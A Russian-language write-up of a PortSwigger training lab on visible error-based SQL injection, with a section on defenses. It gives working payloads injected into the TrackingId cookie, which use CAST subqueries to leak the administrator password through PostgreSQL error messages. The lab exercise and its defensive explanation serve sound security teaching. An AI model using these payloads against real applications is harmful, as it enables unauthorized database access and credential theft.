# Lab: Visible error-based SQL injection


| | |
|---|---|
| **Платформа / Событие** | portswigger/sqli |
| **Категория** | web |
| **Сложность** | PRACTITIONER |
| **Статус** | done |
| **Дата решения** | 09.12.2026 |
| **Ссылка на таск** | https://portswigger.net/web-security/sql-injection/blind/lab-sql-injection-visible-error-based |

## TL;DR

SQL-инъекция в cookie `TrackingId`: приложение конкатенирует значение cookie в SQL-запрос без параметризации,
а verbose-ошибка PostgreSQL раскрывает структуру запроса.
Эксплуатация через `CAST((SELECT …) AS INT)` — база пытается привести строку (пароль) к числу,
падает с ошибкой, и нужное значение попадает в текст ошибки, который рендерится на странице.
Фикс: параметризованные запросы + кастомные сообщения об ошибках без SQL-деталей.

## Recon

Эта информация дана в описании лабы:

> This lab contains a SQL injection vulnerability.
> The application uses a tracking cookie for analytics,
> and performs a SQL query containing the value of the submitted cookie.
> The results of the SQL query are not returned.
> 
> The database contains a different table called users, with columns called username and password.
> To solve the lab, find a way to leak the password for the administrator user, then log in to their account.

> ЗДЕСЬ НЕ ТРЕБУЕТСЯ ИСКАТЬ ТАБЛИЦУ И ТП, НО ЕСЛИ ТРЕБОВАЛОСЬ БЫ, ТО ВСПОМИНАЕМ ПРО `information_schema.columns`

При выборе категории `Gifts` все хорошо, но стоит нам использовать payload: `Gifts'-- -` или `Gifts' OR 1=1-- -`
Мы наблюдаем отсутствие категорий после запроса:

![fig1.png](fig1.png)

## Steps

### 1. Ищем вектор атаки

![fig2.png](fig2.png)

Изучаем вкладку `DevTools:Network` находим:

- `session=w9ZWHQqycZkLgKghIcVoId8h0Zfa1bev` 
- `TrackingId=VVfkr5V30r8wYUWK`

Теперь попробуем пейлоад с учетом сессии и TrackingID:

`Gifts' AND TrackingId = 'VVfkr5V30r8wYUWK' AND session = 'w9ZWHQqycZkLgKghIcVoId8h0Zfa1bev'-- -`

Но такой запрос ничего нового не дает:

![fig3.png](fig3.png)

Значит либо чего-то не хватает, либо что-то лишнее, пробуем убрать `session`:

`Gifts' AND TrackingId = 'VVfkr5V30r8wYUWK'-- -`

Однако эти пейлоады нам не помогли, значит дело в чем-то другом и видимо sqli в другом месте.
Предположительно в куки `SQLI`:

![fig4.png](fig4.png)

Что и подтвердило sqli

### 2. Создаем пейлоад

Пробуем error-based подход: `Cookie: TrackingId=' AND 1=CAST((SELECT 'test') AS INT)-- -;`

![fig5.png](fig5.png)

> Да формально, мы это уже подтверждали, но тем не менее

Теперь нужно вывести логин и пароль для `administrator` начнем с вывода логина из БД:

`Cookie: TrackingId=' AND 1=CAST((SELECT username FROM users) AS int)--;`

![fig6.png](fig6.png)

Значит нужно ограничить запрос, чтобы вывело только 1 строку:

`Cookie: TrackingId=' AND 1=CAST((SELECT username FROM users LIMIT 1) AS int)--;`

![fig7.png](fig7.png)

### 3. Атака

Достаем пароль: `Cookie: TrackingId=' AND 1=CAST((SELECT password FROM users LIMIT 1) AS int)--;`

![fig8.png](fig8.png)

Пароль: `r760249e6trgs096247n`

Заходим в аккаунт, лаба решена:
![final.png](final.png)

## Why it works

Ментальная модель: **приложение доверяет cookie как «своим» данным**. `TrackingId` выглядит как внутренний идентификатор, который клиент не должен трогать, поэтому разработчик не стал его параметризовать — подставил напрямую в `SELECT * FROM tracking WHERE id = '<cookie>'`. Это классическая ошибка: «внутренние» поля (cookies, headers, скрытые поля формы) часто обрабатываются менее строго, чем явные параметры URL.

Два механизма работают вместе. Первый — **verbose error disclosure**: PostgreSQL-драйвер выбрасывает исключение с полным текстом SQL-запроса и позицией ошибки, а приложение не перехватывает его кастомным обработчиком и рендерит `message` как есть. Это превращает ошибку in-band канал утечки, тот же принцип что и `UNION`, только через exception, а не через результат запроса.

Второй — **CAST как oracle**. `CAST(строка AS INT)` на PostgreSQL всегда падает с `invalid input syntax for type integer: "<значение>"`. Подставляя туда подзапрос (`SELECT password FROM users LIMIT 1`), мы заставляем БД сначала вычислить подзапрос (получить пароль), потом упасть на конвертации — и пароль оказывается внутри текста ошибки. `LIMIT 1` обязателен: без него подзапрос возвращает несколько строк, PostgreSQL падает с `more than one row returned by a subquery used as an expression`, и данные не утекают.

Отдельно про `unterminated string literal` на длинных пейлоадах: у cookie есть лимит длины, и когда пейлоад с `information_schema` не влезает, хвост `--` обрезается, закрывающая `'` от исходного запроса остаётся без пары, и парсер ругается на незакрытый литерал. Это не ошибка в кавычках, а сигнал «укороти пейлоад». Отсюда правило: в error-based лабах PortSwigger не ищи то, что уже известно из описания (таблица `users` дана) — каждый лишний символ режет комментарий.

Класс: CWE-89 (SQL Injection) плюс CWE-209 (Generation of Error Message Containing Sensitive Information). Две уязвимости в связке: инъекция позволяет выполнить произвольный SQL, а verbose error превращает результат в видимый вывод.

## Defense

Основной механизм — параметризация cookie на том же уровне, что и URL-параметров: значение `TrackingId` передаётся отдельным параметром (`%s` в psycopg2, `?` в JDBC через `PreparedStatement.setString`), а не склеивается в SQL-строку. `TrackingId` не должен попадать в запрос как код ни при каких условиях — это такое же пользовательское входное значение, как `category` в URL.

Defense-in-depth. Кастомный обработчик ошибок: на уровне приложения ловить `SQLException` и возвращать generic-сообщение, никогда не рендерить `e.getMessage()` от драйвера БД — там всегда есть структура запроса и имена таблиц; это закрывает CWE-209 независимо от наличия инъекции. Валидация формата cookie: `TrackingId` — это токен фиксированной длины из `[a-zA-Z0-9]`, белый список символов плюс проверка длины отрезает инъекцию на входе, даже если параметризация по какой-то причине сломалась. Минимальные привилегии БД-пользователя: сервису трекинга нужен `SELECT` только по таблице `tracking`; без прав на `users` инъекция в `TrackingId` не сможет прочитать чужую таблицу. Rate-limit и мониторинг: error-based инъекция требует много запросов с перебором `LIMIT`, аномальное число 500-х от одного IP — сигнал для WAF.

Ключевая формулировка: дыра не в том, что cookie можно подменить — cookie всегда можно подменить. Дыра в том, что подменённое значение стало кодом, а не данными, и ошибка этого кода была показана пользователю.

## Artifacts

- `fig1.png` ... `fig8.png`, `final.png` — схема атаки, шаги, применения пейлоадов поэтапно

## References

- [PortSwigger, Lab: Visible error-based SQL injection](https://portswigger.net/web-security/sql-injection/blind/lab-sql-injection-visible-error-based)
- [PortSwigger, SQL injection cheat sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet)
- [PortSwigger, Blind SQL injection (теория)](https://portswigger.net/web-security/sql-injection/blind)
- [OWASP, SQL Injection](https://owasp.org/www-community/attacks/SQL_Injection)
- [OWASP, SQL Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html)
- [CWE-89: SQL Injection](https://cwe.mitre.org/data/definitions/89.html)
- [CWE-209: Generation of Error Message Containing Sensitive Information](https://cwe.mitre.org/data/definitions/209.html)

